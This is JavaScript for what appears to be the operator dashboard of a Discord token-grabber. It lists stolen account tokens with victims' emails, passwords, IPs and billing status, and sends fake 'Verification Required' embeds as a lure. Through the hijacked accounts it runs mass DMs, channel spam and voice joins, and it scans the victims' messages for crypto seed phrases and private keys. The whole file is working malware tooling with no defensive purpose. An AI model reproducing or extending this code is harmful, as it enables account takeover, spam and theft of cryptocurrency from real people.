
var IDENT = 'test123';
var TOKEN_DATA = {"valid": [], "invalid": []};
var SERVERS = [{"server_int": 1, "guild_name": "Test", "guild_id": "123", "verify_role_id": "456", "member_count": 100}];
var _statsRange = 'all';
var _prevTokens = new Set();
var _prevNitroTokens = new Set();
var _prevBillingTokens = new Set();

// ── Tabs ──
document.querySelectorAll('.tab').forEach(function(tab){
    tab.addEventListener('click',function(){
        document.querySelectorAll('.tab').forEach(function(t){t.classList.remove('active')});
        document.querySelectorAll('.panel').forEach(function(p){p.classList.remove('active')});
        tab.classList.add('active');
        document.getElementById('panel-'+tab.dataset.tab).classList.add('active');
        var sw=document.getElementById('search-wrap');
        if(sw) sw.style.display=(tab.dataset.tab==='valid'||tab.dataset.tab==='invalid')?'':'none';
    });
});

// ── Helpers ──
function gv(id){return document.getElementById(id).value}
function esc(s){var d=document.createElement('div');d.textContent=String(s);return d.innerHTML}

// ── Token card rendering ──
function renderTokenCard(t, showToken){
    var uname = t.display_name || t.username || '?';
    var uid = t.user_id || '?';
    var first = uname ? uname[0].toUpperCase() : '?';
    var av = t.avatar_url
        ? '<img src="'+esc(t.avatar_url)+'" alt="">'
        : esc(first);
    var badges = '';
    if(t.nitro){
        var ntMap = {0:'',1:'Classic',2:'Nitro',3:'Basic',4:'Opal',5:'Emerald',6:'Diamond'};
        var nt = ntMap[t.nitro_type||0]||'Nitro';
        badges += '<span class="badge nitro">'+(nt||'Nitro')+'</span>';
    }
    if(t.has_billing) badges += '<span class="badge billing">Billing</span>';
    if(t.mfa) badges += '<span class="badge mfa">2FA</span>';
    if(t.phone && t.phone!=='N/A') badges += '<span class="badge phone">Phone</span>';
    if(t.server_int) badges += '<span class="badge server">/'+t.server_int+'</span>';
    var details = '';
    var fields = [['Email','email'],['Phone','phone'],['Password','password'],
        ['IP','ip'],['Friends','friend_count']];
    for(var i=0;i<fields.length;i++){
        var lbl=fields[i][0], key=fields[i][1], val=t[key];
        if(val && val!=='N/A' && val!=='?' && val!==0)
            details += '<div class="lbl">'+esc(lbl)+'</div><div class="val">'+esc(val)+'</div>';
    }
    var creationTs = snowflakeToDate(t.user_id);
    if(creationTs){
        var cd = new Date(creationTs);
        details += '<div class="lbl">Created</div><div class="val">'+cd.toLocaleDateString('en-US',{year:'numeric',month:'short',day:'numeric'})+'</div>';
    }
    var tokenDisplay = showToken ? esc(t.token||'?') : '\u2022\u2022\u2022\u2022\u2022\u2022\u2022\u2022';
    var nitroClass = t.nitro ? ' nitro-card' : '';
    var actionsHtml = showToken
        ? '<div class="card-actions"><button class="manage-btn" data-manage-token="'+esc(t.token||'')+'">Manage</button><button class="remove-btn" title="Remove token" data-rm-token="'+esc(t.token||'')+'">&times;</button></div>'
        : '<div class="card-actions"><button class="remove-btn" title="Remove token" data-rm-token="'+esc(t.token||'')+'">&times;</button></div>';
    return '<div class="token-card'+nitroClass+'">'+actionsHtml+
        '<div class="user-row"><div class="avatar">'+av+'</div>'+
        '<div><div class="uname">'+esc(uname)+'</div><div class="uid">'+esc(uid)+'</div></div></div>'+
        '<div class="details">'+details+'</div>'+
        '<div class="badge-row">'+badges+'</div>'+
        '<div class="token-str" title="Click to copy">'+tokenDisplay+'</div></div>';
}

function isOgUsername(name){
    if(!name) return false;
    var n = name.toLowerCase();
    return n.length >= 2 && n.length <= 4 && /^[a-z]+$/.test(n);
}
function snowflakeToDate(id){
    if(!id) return 0;
    try{ return Number(BigInt(id) >> 22n) + 1420070400000; }catch(e){ return 0; }
}
function sortTokens(tokens, sortBy){
    var arr = tokens.slice();
    switch(sortBy){
        case 'nitro': arr.sort(function(a,b){ return (b.nitro?1:0)-(a.nitro?1:0); }); break;
        case 'billing': arr.sort(function(a,b){ return (b.has_billing?1:0)-(a.has_billing?1:0); }); break;
        case 'newly_grabbed': arr.sort(function(a,b){
            var da=a.captured_at?new Date(a.captured_at).getTime():0;
            var db=b.captured_at?new Date(b.captured_at).getTime():0; return db-da; }); break;
        case 'early_supporter': arr.sort(function(a,b){ return ((b.badges||0)&512?1:0)-((a.badges||0)&512?1:0); }); break;
        case 'og_username': arr.sort(function(a,b){
            var ao=isOgUsername(a.username)?1:0, bo=isOgUsername(b.username)?1:0;
            if(ao!==bo) return bo-ao;
            if(ao&&bo) return (a.username||'').length-(b.username||'').length; return 0; }); break;
        case 'creation_date': arr.sort(function(a,b){ return snowflakeToDate(a.user_id)-snowflakeToDate(b.user_id); }); break;
    }
    return arr;
}

function removeToken(btn){
    var token = btn.getAttribute('data-rm-token');
    if(!token || !confirm('Remove this token?')) return;
    var card = btn.closest('.token-card');
    card.style.opacity='0.4'; card.style.pointerEvents='none';
    fetch('/'+IDENT+'/delete_token',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({token:token})}).then(function(r){return r.json()}).then(function(j){
        if(j.ok){
            TOKEN_DATA.valid=(TOKEN_DATA.valid||[]).filter(function(t){return t.token!==token});
            TOKEN_DATA.invalid=(TOKEN_DATA.invalid||[]).filter(function(t){return t.token!==token});
            renderAll();
        } else { card.style.opacity='1'; card.style.pointerEvents=''; alert(j.error||'Failed'); }
    }).catch(function(){ card.style.opacity='1'; card.style.pointerEvents=''; });
}

function findTokenByStr(tok){
    var all=(TOKEN_DATA.valid||[]).concat(TOKEN_DATA.invalid||[]);
    for(var i=0;i<all.length;i++) if(all[i].token===tok) return all[i];
    return null;
}
function openTokenManage(tok){
    var t=findTokenByStr(tok);
    if(!t) return;
    var old=document.getElementById('tm-overlay-live');
    if(old) old.remove();
    var uname=t.display_name||t.username||'?';
    var first=uname?uname[0].toUpperCase():'?';
    var av=t.avatar_url?'<img src="'+esc(t.avatar_url)+'" alt="">':esc(first);
    var creationTs=snowflakeToDate(t.user_id);
    var creationStr=creationTs?new Date(creationTs).toLocaleDateString('en-US',{year:'numeric',month:'short',day:'numeric'}):'N/A';
    var grabStr=t.captured_at?new Date(t.captured_at).toLocaleString():'N/A';
    var infoRows='';
    var infoFields=[['Email',t.email],['Phone',t.phone],['Password',t.password],['IP',t.ip],
        ['Account Created',creationStr],['Grabbed',grabStr],['User ID',t.user_id],
        ['Username',t.username],['Display Name',t.display_name],
        ['Nitro Type',(function(){var m={0:'None',1:'Classic',2:'Nitro',3:'Basic',4:'Opal',5:'Emerald',6:'Diamond'};return t.nitro?(m[t.nitro_type||0]||'Nitro'):'None'})()],
        ['2FA',t.mfa?'Yes':'No'],['Billing',t.has_billing?(t.billing_type||'Yes'):'No'],
        ['Verified',t.verified?'Yes':'No'],['Guilds',t.guilds_count||0],['Friends',t.friend_count||0],
        ['Badges',t.badges||0]];
    for(var i=0;i<infoFields.length;i++){
        var v=infoFields[i][1];
        if(v===undefined||v===null) v='';
        infoRows+='<div class="lbl">'+esc(infoFields[i][0])+'</div><div class="val">'+esc(String(v))+'</div>';
    }
    var eTok=esc(tok);
    var html='<div class="tm-overlay" id="tm-overlay-live" onclick="if(event.target===this)this.remove()">'+
    '<div class="tm-panel">'+
    '<div class="tm-header"><div class="tm-av">'+av+'</div><div><div class="tm-name">'+esc(uname)+'</div><div class="tm-uid">'+esc(t.user_id||'?')+'</div></div>'+
    '<button class="tm-close" onclick="document.getElementById(\'tm-overlay-live\').remove()">&times;</button></div>'+
    '<div class="tm-actions">'+
    '<div class="tm-action-btn" onclick="openTokenAction(\'mass_dm\',\''+eTok+'\')"><div class="tm-aicon">&#128172;</div><div class="tm-albl">Mass DM</div></div>'+
    '<div class="tm-action-btn" onclick="openTokenAction(\'channel_spam\',\''+eTok+'\')"><div class="tm-aicon">&#128226;</div><div class="tm-albl">Channel Spam</div></div>'+
    '<div class="tm-action-btn" onclick="openTokenAction(\'join_voice\',\''+eTok+'\')"><div class="tm-aicon">&#127908;</div><div class="tm-albl">Join Voice</div></div>'+
    '</div>'+
    '<div class="tm-info"><h4>All Info</h4><div class="tm-info-grid">'+infoRows+'</div></div>'+
    '</div></div>';
    var d=document.createElement('div');d.innerHTML=html;
    document.body.appendChild(d.firstChild);
}
function openTokenAction(action,tok){
    document.getElementById('tm-overlay-live').remove();
    openPanel(action);
    var tokInput=document.getElementById('aptok-'+action);
    if(tokInput) tokInput.value='1';
    window._singleToken=tok;
}
function startAction(action){
    var params=PANEL_DEFS[action].getParams();
    params.action=action;
    params.token_limit=document.getElementById('aptok-'+action).value||'0';
    if(window._singleToken){
        params.specific_token=window._singleToken;
        window._singleToken=null;
    }
    var c=document.getElementById('apconsole-'+action);
    if(c) c.innerHTML='';
    _logIdx[action]=0;
    _actionDone[action]=false;
    _seenRunning[action]=false;
    var def=PANEL_DEFS[action];
    for(var i=0;i<def.stats.length;i++){
        var el=document.getElementById('apstat-'+action+'-'+def.stats[i][0]);
        if(el) el.textContent='0';
    }
    document.getElementById('apstart-'+action).disabled=true;
    document.getElementById('apstop-'+action).disabled=false;
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(params)}).then(function(r){return r.json()}).then(function(j){
        if(j.error){
            var c2=document.getElementById('apconsole-'+action);
            if(c2){ c2.innerHTML+='<div><span class="c-red">Error: '+esc(j.error)+'</span></div>'; }
            document.getElementById('apstart-'+action).disabled=false;
            document.getElementById('apstop-'+action).disabled=true;
            _actionDone[action]=true;
        }
    }).catch(function(){
        document.getElementById('apstart-'+action).disabled=false;
        document.getElementById('apstop-'+action).disabled=true;
        _actionDone[action]=true;
    });
}

var _gridPages = {};
var _GRID_PAGE_SIZE = 50;
function renderGrid(tokens, containerId, showToken){
    var el = document.getElementById(containerId);
    if(!tokens.length){
        el.className = '';
        _gridPages[containerId] = 0;
        el.innerHTML = '<div class="empty-state"><div class="icon">'+(showToken?'\ud83d\udced':'\ud83d\uddd1\ufe0f')+'</div><p>'+
            (showToken?'No valid tokens yet.':'No invalid tokens.')+'</p></div>';
        return;
    }
    el.className = 'token-grid';
    var page = _gridPages[containerId] || 0;
    var totalPages = Math.ceil(tokens.length / _GRID_PAGE_SIZE);
    if(page >= totalPages) page = totalPages - 1;
    if(page < 0) page = 0;
    _gridPages[containerId] = page;
    var start = page * _GRID_PAGE_SIZE;
    var end = Math.min(start + _GRID_PAGE_SIZE, tokens.length);
    var html = '';
    for(var i=start;i<end;i++) html += renderTokenCard(tokens[i], showToken);
    if(totalPages > 1){
        html += '<div style="grid-column:1/-1;display:flex;align-items:center;justify-content:center;gap:12px;padding:12px 0">';
        html += '<button class="action-btn blue" style="padding:6px 14px;font-size:13px" onclick="gridPrev(\''+containerId+'\')" '+(page===0?'disabled':'')+'>← Prev</button>';
        html += '<span style="color:#94a3b8;font-size:13px">Page '+(page+1)+' / '+totalPages+' ('+tokens.length+' tokens)</span>';
        html += '<button class="action-btn blue" style="padding:6px 14px;font-size:13px" onclick="gridNext(\''+containerId+'\','+totalPages+')" '+(page>=totalPages-1?'disabled':'')+'>Next →</button>';
        html += '</div>';
    }
    el.innerHTML = html;
    el.querySelectorAll('.token-str').forEach(function(s){
        s.addEventListener('click',function(){
            navigator.clipboard.writeText(s.textContent.trim());
            var orig=s.style.borderColor;
            s.style.borderColor='#22c55e';
            setTimeout(function(){s.style.borderColor=orig},800);
        });
    });
    el.querySelectorAll('.remove-btn').forEach(function(b){
        b.addEventListener('click',function(){ removeToken(b); });
    });
    el.querySelectorAll('.manage-btn').forEach(function(b){
        b.addEventListener('click',function(){ openTokenManage(b.getAttribute('data-manage-token')); });
    });
}
function gridPrev(cid){ _gridPages[cid]=Math.max(0,(_gridPages[cid]||0)-1); renderAll(); }
function gridNext(cid,tp){ _gridPages[cid]=Math.min(tp-1,(_gridPages[cid]||0)+1); renderAll(); }

// ── Stats with time filter ──
function filterByRange(tokens, range){
    if(range==='all') return tokens;
    var now=Date.now();
    var ms={hour:3600000,day:86400000,week:604800000};
    var cutoff=now-(ms[range]||0);
    return tokens.filter(function(t){
        if(!t.captured_at) return false;
        return new Date(t.captured_at).getTime()>=cutoff;
    });
}
function setStatsRange(range){
    _statsRange=range;
    document.querySelectorAll('.sf-btn').forEach(function(b){b.classList.remove('active')});
    document.querySelector('.sf-btn[data-range="'+range+'"]').classList.add('active');
    updateStats();
}
function updateStats(){
    var v=filterByRange(TOKEN_DATA.valid||[],_statsRange);
    var inv=filterByRange(TOKEN_DATA.invalid||[],_statsRange);
    document.getElementById('stat-valid').textContent=v.length;
    document.getElementById('stat-invalid').textContent=inv.length;
    document.getElementById('stat-nitro').textContent=v.filter(function(t){return t.nitro}).length;
    document.getElementById('stat-billing').textContent=v.filter(function(t){return t.has_billing}).length;
}

// ── Embed Builder ──
function updateEmbedPreview(){
    var title = document.getElementById('embed-title').value || 'Verification Required';
    var desc = document.getElementById('embed-desc').value || '';
    var color = document.getElementById('embed-color').value || '#5865F2';
    var srv = getSelectedServer();
    var sname = (srv && srv.guild_name) ? srv.guild_name : 'Server';
    desc = desc.replace(/\{server_name\}/g, sname);
    document.getElementById('embed-preview-title').textContent = title;
    document.getElementById('embed-preview-desc').innerHTML = desc.replace(/\n/g,'<br>');
    document.getElementById('embed-preview').style.borderLeftColor = color;
}
setInterval(updateEmbedPreview, 500);

function sendVerifyEmbed(){
    var srv = getSelectedServer();
    if(!srv){ alert('Select a server first'); return; }
    var channelId = gv('embed-channel-id').trim();
    if(!channelId){ alert('Enter a channel ID'); return; }
    var title = gv('embed-title') || 'Verification Required';
    var desc = gv('embed-desc') || '';
    var color = gv('embed-color') || '#5865F2';
    var btn = document.getElementById('embed-send-btn');
    btn.disabled=true; btn.textContent='Sending...';
    document.getElementById('embed-error').style.display='none';
    fetch('/'+IDENT+'/send_embed',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({channel_id:channelId,server_int:srv.server_int,title:title,description:desc,color:color})
    }).then(function(r){return r.json()}).then(function(j){
        btn.disabled=false; btn.textContent='Send Embed';
        if(j.ok){
            var msg=document.getElementById('embed-send-msg');
            msg.classList.add('show');
            setTimeout(function(){msg.classList.remove('show')},2000);
        } else {
            var err=document.getElementById('embed-error');
            err.textContent=j.error||'Failed to send embed';
            err.style.display='block';
        }
    }).catch(function(e){
        btn.disabled=false; btn.textContent='Send Embed';
        var err=document.getElementById('embed-error');
        err.textContent='Network error';
        err.style.display='block';
    });
}

function filterBySearch(tokens){
    var q=(document.getElementById('token-search').value||'').trim().toLowerCase();
    if(!q) return tokens;
    return tokens.filter(function(t){
        var u=(t.username||'').toLowerCase();
        var d=(t.display_name||'').toLowerCase();
        var id=(t.user_id||'').toLowerCase();
        return u.indexOf(q)!==-1||d.indexOf(q)!==-1||id.indexOf(q)!==-1;
    });
}
function renderAll(){
    var vs=document.getElementById('sort-valid').value;
    var is_=document.getElementById('sort-invalid').value;
    renderGrid(sortTokens(filterBySearch(dedupeValid(TOKEN_DATA.valid||[])),vs),'valid-grid',true);
    renderGrid(sortTokens(filterBySearch(TOKEN_DATA.invalid||[]),is_),'invalid-grid',false);
    updateStats();
}
renderAll();
// Load full token data on page load
(function(){
    fetch('/'+IDENT+'/tokens_json').then(function(r){return r.json()}).then(function(data){
        if(data.valid!==undefined){
            TOKEN_DATA.valid=dedupeValid(data.valid);
            TOKEN_DATA.invalid=data.invalid;
            _prevTokens=new Set(TOKEN_DATA.valid.map(function(t){return t.token}));
            _prevNitroTokens=new Set(TOKEN_DATA.valid.filter(function(t){return t.nitro}).map(function(t){return t.token}));
            _prevBillingTokens=new Set(TOKEN_DATA.valid.filter(function(t){return t.has_billing}).map(function(t){return t.token}));
            renderAll();
        }
    }).catch(function(e){ console.error('Failed to load tokens:', e); });
})();

// ── Save config ──
function saveConfig(){
    var data={
        webhook:document.getElementById('cfg-webhook').value,
        dm_message:document.getElementById('cfg-dm-message').value
    };
    fetch('/'+IDENT+'/config',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify(data)}).then(function(r){return r.json()}).then(function(j){
        if(j.ok){
            var msg=document.getElementById('save-msg');
            msg.classList.add('show');
            setTimeout(function(){msg.classList.remove('show')},2000);
        }
    });
}

// ── Live polling ──
function dedupeValid(tokens){
    var seen={}; var out=[];
    for(var i=0;i<tokens.length;i++){
        var uid=tokens[i].user_id;
        if(uid && uid!=='?' && seen[uid]) continue;
        if(uid && uid!=='?') seen[uid]=true;
        out.push(tokens[i]);
    }
    return out;
}
var _lastTokenVersion = '';
var _fetchingFullTokens = false;
function fetchTokensLive(){
    fetch('/'+IDENT+'/tokens_summary').then(function(r){return r.json()}).then(function(s){
        if(!s.version) return;
        document.getElementById('stat-valid').textContent=s.valid_count;
        document.getElementById('stat-invalid').textContent=s.invalid_count;
        if(s.version !== _lastTokenVersion && !_fetchingFullTokens){
            _fetchingFullTokens = true;
            fetch('/'+IDENT+'/tokens_json').then(function(r){return r.json()}).then(function(data){
                if(data.valid!==undefined){
                    checkForNewTokenSounds(data);
                    TOKEN_DATA.valid=dedupeValid(data.valid);
                    TOKEN_DATA.invalid=data.invalid;
                    renderAll();
                }
                _lastTokenVersion = s.version;
                _fetchingFullTokens = false;
            }).catch(function(){ _fetchingFullTokens = false; });
        }
    }).catch(function(){});
}

// ── Auto-recheck: move dead tokens to invalid every 60s ──
var _autoRecheckRunning=false;
function autoRecheck(){
    if(_autoRecheckRunning) return;
    var valid=TOKEN_DATA.valid||[];
    if(!valid.length) return;
    _autoRecheckRunning=true;
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({action:'recheck'})}).then(function(r){return r.json()}).then(function(){
        _autoRecheckRunning=false;
    }).catch(function(){ _autoRecheckRunning=false; });
}
// Auto-recheck every 3 minutes — removes invalid tokens automatically
setInterval(autoRecheck, 180000);

// ── Action running state highlights ──
var _ACTION_KEYS=['mass_dm','channel_spam','join_voice','recheck','scan_messages'];
function pollRunningActions(){
    var promises=_ACTION_KEYS.map(function(a){
        return fetch('/'+IDENT+'/action_logs?action='+a+'&since=999999').then(function(r){return r.json()}).then(function(j){
            return {action:a, running:j.running};
        }).catch(function(){ return {action:a, running:false}; });
    });
    Promise.all(promises).then(function(results){
        for(var i=0;i<results.length;i++){
            var card=document.getElementById('card-'+results[i].action);
            if(!card) continue;
            var btn=card.querySelector('.action-btn');
            if(!btn) continue;
            if(results[i].running){
                btn.className='action-btn green';
            } else {
                if(results[i].action==='scan_messages') btn.className='action-btn yellow';
                else btn.className='action-btn blue';
            }
        }
    });
}
setInterval(pollRunningActions, 3000);
pollRunningActions();

// ── Copy / Export simple actions ──
function copyAllTokens(){
    var tokens=TOKEN_DATA.valid||[];
    var text=tokens.map(function(t){return t.token}).join('\n');
    navigator.clipboard.writeText(text);
}
function doExport(){
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({action:'export'})}).then(function(r){return r.json()}).then(function(j){
        if(j.download){
            var blob=new Blob([j.download],{type:'text/plain'});
            var a=document.createElement('a');
            a.href=URL.createObjectURL(blob);
            a.download='tokens_'+IDENT+'.txt';
            a.click();
        }
    });
}

// ══════════════════════════════════════════════
//  Action Panel Popup System (like data_hub.py)
// ══════════════════════════════════════════════
var _openPanels = {};
var _pollTimers = {};

// Panel definitions: config fields, stats, description
var PANEL_DEFS = {
    mass_dm: {
        title: '\ud83d\udcac Mass DM',
        desc: 'Blast all guild channels (@everyone) + open DMs',
        config: function(){
            return '<div class="ap-row"><label>Message</label><input type="text" id="ap-mass_dm-msg" placeholder="Enter message..." style="flex:1"></div>'+
            '<div class="ap-row"><label>Guild delay</label><input type="number" id="ap-mass_dm-gdelay" value="0.4" style="width:60px" step="0.1">'+
            '<label>DM delay</label><input type="number" id="ap-mass_dm-dmdelay" value="0.8" style="width:60px" step="0.1">'+
            '<label>Threads</label><input type="number" id="ap-mass_dm-threads" value="10" style="width:50px"></div>';
        },
        stats: [['guild_sent','Guild Msgs','#22c55e'],['dm_sent','DMs Sent','#22c55e'],['failed','Failed','#ef4444'],['dead','Dead','#ef4444'],['ratelimit','Rate-limited','#eab308'],['tokens_done','Tokens Done','#06b6d4']],
        getParams: function(){ return {message:gv('ap-mass_dm-msg'),guild_delay:gv('ap-mass_dm-gdelay'),dm_delay:gv('ap-mass_dm-dmdelay'),threads:gv('ap-mass_dm-threads')}; }
    },
    channel_spam: {
        title: '\ud83d\udce2 Channel Spam',
        desc: 'Spam a channel with all tokens',
        config: function(){
            return '<div class="ap-row"><label>Channel</label><input type="text" id="ap-channel_spam-ch" placeholder="Channel ID" style="width:200px">'+
            '<label>Guild</label><input type="text" id="ap-channel_spam-guild" placeholder="Guild ID" style="width:200px"></div>'+
            '<div class="ap-row"><label>Message</label><input type="text" id="ap-channel_spam-msg" placeholder="Spam message..." style="flex:1"></div>'+
            '<div class="ap-row"><label>Delay</label><input type="number" id="ap-channel_spam-delay" value="1.0" style="width:60px" step="0.1">'+
            '<label>Msgs/token</label><input type="number" id="ap-channel_spam-count" value="10" style="width:60px"></div>';
        },
        stats: [['sent','Sent','#22c55e'],['failed','Failed','#ef4444'],['ratelimit','Rate-limited','#eab308']],
        getParams: function(){ return {channel_id:gv('ap-channel_spam-ch'),guild_id:gv('ap-channel_spam-guild'),message:gv('ap-channel_spam-msg'),delay:gv('ap-channel_spam-delay'),count:gv('ap-channel_spam-count')}; }
    },
    join_voice: {
        title: '\ud83c\udf99 Join Voice',
        desc: 'Join voice · leave Channel ID empty to auto-disperse across all VCs',
        config: function(){
            return '<div class="ap-row"><label>Guild ID</label><input type="text" id="ap-join_voice-guild" placeholder="Guild ID" style="width:200px">'+
            '<label>Channel ID</label><input type="text" id="ap-join_voice-ch" placeholder="(empty = all VCs)" style="width:200px"></div>';
        },
        stats: [['connected','Connected','#22c55e'],['failed','Failed','#ef4444']],
        getParams: function(){ return {guild_id:gv('ap-join_voice-guild'),channel_id:gv('ap-join_voice-ch')}; }
    },
    recheck: {
        title: '\ud83d\udd04 Re-check Tokens',
        desc: 'Verify which tokens are still valid',
        config: function(){ return '<div class="ap-row"><span class="ap-hint">Will check all valid tokens against Discord API</span></div>'; },
        stats: [['valid','Still Valid','#22c55e'],['dead','Removed','#ef4444'],['errors','Errors','#eab308']],
        getParams: function(){ return {}; }
    },
    scan_messages: {
        title: '\ud83d\udd0d Scan Messages',
        desc: 'Scan DMs & guilds for seed phrases & private keys',
        config: function(){ return '<div class="ap-row"><span class="ap-hint">Scans DM channels and guild channels for BIP39 seed phrases, ETH/BTC/SOL private keys</span></div>'; },
        stats: [['scanned','Tokens Scanned','#06b6d4'],['found','Findings','#22c55e'],['errors','Errors','#ef4444']],
        getParams: function(){ return {}; }
    },
    import: {
        title: 'Import Tokens',
        desc: 'Import and fetch info for new tokens',
        config: function(){ return '<div class="ap-row"><span class="ap-hint">Tokens from the import box will be used</span></div>'; },
        stats: [['added','Added','#22c55e'],['dead','Dead','#ef4444'],['duplicate','Duplicates','#eab308']],
        getParams: function(){
            var text=document.getElementById('import-tokens-text').value.trim();
            var tokens=text.split('\n').map(function(t){return t.trim()}).filter(function(t){return t.length>0});
            return {tokens:tokens};
        }
    }
};

function buildPanelHTML(action){
    var def = PANEL_DEFS[action];
    if(!def) return '';
    var statsHtml = '';
    for(var i=0;i<def.stats.length;i++){
        var s=def.stats[i];
        statsHtml += '<div class="ap-stat"><span class="ap-stat-val" id="apstat-'+action+'-'+s[0]+'" style="color:'+s[2]+'">0</span><span class="ap-stat-lbl">'+esc(s[1])+'</span></div>';
    }
    return '<div class="ap-overlay" id="ap-overlay-'+action+'" onclick="if(event.target===this)closePanel(\''+action+'\')">'+
    '<div class="ap-panel">'+
    '<div class="ap-header"><h3>'+def.title+'</h3><span class="ap-desc">'+esc(def.desc)+'</span></div>'+
    '<div class="ap-topbar">'+
    '<button class="ap-btn-start" id="apstart-'+action+'" onclick="startAction(\''+action+'\')">\u25b6  Start</button>'+
    '<button class="ap-btn-stop" id="apstop-'+action+'" onclick="stopAction(\''+action+'\')" disabled>\u23f9  Stop</button>'+
    '<span class="ap-lbl"># Tokens:</span><input type="text" class="ap-tok-input" id="aptok-'+action+'" value="0" title="0 = all">'+
    '<span class="ap-lbl">(0=all)</span>'+
    '<button class="ap-btn-hide" onclick="closePanel(\''+action+'\')">Hide</button>'+
    '</div>'+
    '<div class="ap-config">'+def.config()+'</div>'+
    '<div class="ap-stats" id="apstats-'+action+'">'+statsHtml+'</div>'+
    '<div class="ap-console" id="apconsole-'+action+'"></div>'+
    '</div></div>';
}

function openPanel(action){
    if(_openPanels[action]){
        document.getElementById('ap-overlay-'+action).style.display='flex';
        startLogPoll(action);
        return;
    }
    var html = buildPanelHTML(action);
    var div = document.createElement('div');
    div.innerHTML = html;
    document.body.appendChild(div.firstChild);
    _openPanels[action] = true;
    startLogPoll(action);
}

function closePanel(action){
    var el = document.getElementById('ap-overlay-'+action);
    if(el) el.style.display='none';
    // Stop polling when hidden
    if(_pollTimers[action]){ clearTimeout(_pollTimers[action]); _pollTimers[action]=null; }
}

var _logIdx = {};
var _actionDone = {};
var _seenRunning = {};
function startLogPoll(action){
    if(_pollTimers[action]) return;
    if(!_logIdx[action]) _logIdx[action] = 0;
    function poll(){
        fetch('/'+IDENT+'/action_logs?action='+action+'&since='+_logIdx[action]).then(function(r){return r.json()}).then(function(j){
            var console_el = document.getElementById('apconsole-'+action);
            if(!console_el) return;
            var logs = j.logs || [];
            for(var i=0;i<logs.length;i++){
                var l = logs[i];
                var line = document.createElement('div');
                line.innerHTML = '<span class="ts">['+esc(l.ts)+'] </span><span class="c-'+(l.tag||'white')+'">'+esc(l.text)+'</span>';
                console_el.appendChild(line);
            }
            _logIdx[action] += logs.length;
            if(logs.length > 0) console_el.scrollTop = console_el.scrollHeight;
            var stats = j.stats || {};
            for(var k in stats){
                var el = document.getElementById('apstat-'+action+'-'+k);
                if(el) el.textContent = stats[k];
            }
            if(j.running === true) _seenRunning[action] = true;
            if(j.running === false && _seenRunning[action] && !_actionDone[action]){
                _actionDone[action] = true;
                var startBtn = document.getElementById('apstart-'+action);
                var stopBtn = document.getElementById('apstop-'+action);
                if(startBtn) startBtn.disabled = false;
                if(stopBtn) stopBtn.disabled = true;
                if(logs.length > 0) fetchTokensLive();
            }
            if(document.getElementById('ap-overlay-'+action) &&
               document.getElementById('ap-overlay-'+action).style.display !== 'none'){
                _pollTimers[action] = setTimeout(poll, 150);
            } else {
                _pollTimers[action] = null;
            }
        }).catch(function(){ _pollTimers[action] = setTimeout(poll, 1000); });
    }
    poll();
}

function stopAction(action){
    document.getElementById('apstop-'+action).disabled = true;
    fetch('/'+IDENT+'/action',{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({action:'stop',target:action})}).then(function(r){return r.json()});
}

function confirmAction(action,text){
    _pendingAction=action;
    document.getElementById('confirm-text').textContent=text;
    document.getElementById('confirm-overlay').style.display='flex';
}
var _pendingAction='';
function hideConfirm(){document.getElementById('confirm-overlay').style.display='none';_pendingAction=''}
function doConfirmedAction(){hideConfirm();openPanel(_pendingAction);startAction(_pendingAction);}

// ── Sound Effects (Web Audio API) ──
var _audioCtx=null;
function _aud(){if(!_audioCtx)_audioCtx=new(window.AudioContext||window.webkitAudioContext)();return _audioCtx}
function playDing(){
    var c=_aud(),t=c.currentTime;
    var o=c.createOscillator(),g=c.createGain();
    o.connect(g);g.connect(c.destination);
    o.frequency.value=1046.5;o.type='sine';
    g.gain.setValueAtTime(0.5,t);g.gain.exponentialRampToValueAtTime(0.01,t+0.4);
    o.start(t);o.stop(t+0.4);
}
function playNitroAlert(){
    var c=_aud(),t=c.currentTime;
    [[880,0,0.2],[1108.7,0.2,0.3]].forEach(function(n){
        var o=c.createOscillator(),g=c.createGain();
        o.connect(g);g.connect(c.destination);
        o.frequency.value=n[0];o.type='triangle';
        g.gain.setValueAtTime(0.5,t+n[1]);g.gain.exponentialRampToValueAtTime(0.01,t+n[1]+n[2]);
        o.start(t+n[1]);o.stop(t+n[1]+n[2]);
    });
}
function playBillingAlert(){
    var c=_aud(),t=c.currentTime;
    var o=c.createOscillator(),o2=c.createOscillator(),g=c.createGain();
    o.connect(g);o2.connect(g);g.connect(c.destination);
    o.frequency.value=1046.5;o2.frequency.value=1318.5;
    o.type='sine';o2.type='sine';
    g.gain.setValueAtTime(0.4,t);g.gain.exponentialRampToValueAtTime(0.01,t+0.5);
    o.start(t);o2.start(t+0.15);o.stop(t+0.5);o2.stop(t+0.5);
}
function playSeedAlert(){
    var c=_aud(),t=c.currentTime;
    [[1046.5,0,0.25],[1318.5,0.25,0.25],[1568.0,0.5,0.4]].forEach(function(n){
        var o=c.createOscillator(),o2=c.createOscillator(),g=c.createGain();
        o.connect(g);o2.connect(g);g.connect(c.destination);
        o.frequency.value=n[0];o2.frequency.value=n[0]*2;
        o.type='sine';o2.type='sine';
        g.gain.setValueAtTime(0.6,t+n[1]);g.gain.linearRampToValueAtTime(0.01,t+n[1]+n[2]);
        o.start(t+n[1]);o2.start(t+n[1]);o.stop(t+n[1]+n[2]);o2.stop(t+n[1]+n[2]);
    });
}

// ── Notifier Settings ──
function loadNotifierSettings(){
    try{var s=JSON.parse(localStorage.getItem('notifier_settings')||'{}');
    document.getElementById('snd-new-token').checked=s.newToken!==false;
    document.getElementById('snd-nitro').checked=s.nitro!==false;
    document.getElementById('snd-billing').checked=s.billing!==false;
    document.getElementById('snd-seed').checked=s.seed!==false;}catch(e){}
}
function saveNotifierSettings(){
    localStorage.setItem('notifier_settings',JSON.stringify({
    newToken:document.getElementById('snd-new-token').checked,
    nitro:document.getElementById('snd-nitro').checked,
    billing:document.getElementById('snd-billing').checked,
    seed:document.getElementById('snd-seed').checked}));
}
function openNotifier(){document.getElementById('notifier-overlay').style.display='flex';loadNotifierSettings();loadFindings()}
function closeNotifier(){saveNotifierSettings();document.getElementById('notifier-overlay').style.display='none'}
